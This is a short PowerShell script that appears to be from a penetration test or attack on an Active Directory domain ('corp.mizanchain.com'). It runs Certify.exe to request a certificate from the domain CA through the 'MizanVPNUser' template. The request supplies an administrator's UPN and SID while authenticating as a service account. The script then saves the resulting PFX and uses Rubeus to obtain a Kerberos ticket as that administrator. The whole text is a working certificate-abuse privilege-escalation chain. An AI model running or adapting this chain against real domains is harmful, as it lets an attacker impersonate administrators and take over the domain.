$ErrorActionPreference='Continue'
Remove-Item C:\Temp\rq2.txt -ErrorAction SilentlyContinue
& C:\Temp\Certify.exe request --ca ca01.corp.mizanchain.com\MizanChain-Root-CA --template MizanVPNUser --subject "CN=Renzon Cruz (admin)" --upn adm.r.cruz@mizanchain.com --sid "S-1-5-21-2125119760-3374649821-188723107-1127" --username corp.mizanchain.com\svc_settle --password "<svc_settle password>" --out-file C:\Temp\rq2.txt 2>&1 | Out-Null
Start-Sleep 2
$lines = Get-Content C:\Temp\rq2.txt
$b64 = ($lines | Where-Object { $_ -match '^[A-Za-z0-9+/=]{200,}$' }) -join ''
"B64LEN $($b64.Length)"
if($b64.Length -gt 500){ [IO.File]::WriteAllBytes('C:\Temp\ad4.pfx',[Convert]::FromBase64String($b64)); "PFX " + (Get-Item C:\Temp\ad4.pfx).Length }
"=== TGT"
$t = & C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad4.pfx /domain:corp.mizanchain.com /dc:10.10.1.10 /outfile:C:\Temp\ad4.kirbi /nowrap 2>&1 | Out-String
$t.Substring([Math]::Max(0,$t.Length-900))
"=== KIRBI"; if(Test-Path C:\Temp\ad4.kirbi){ (Get-Item C:\Temp\ad4.kirbi).Length }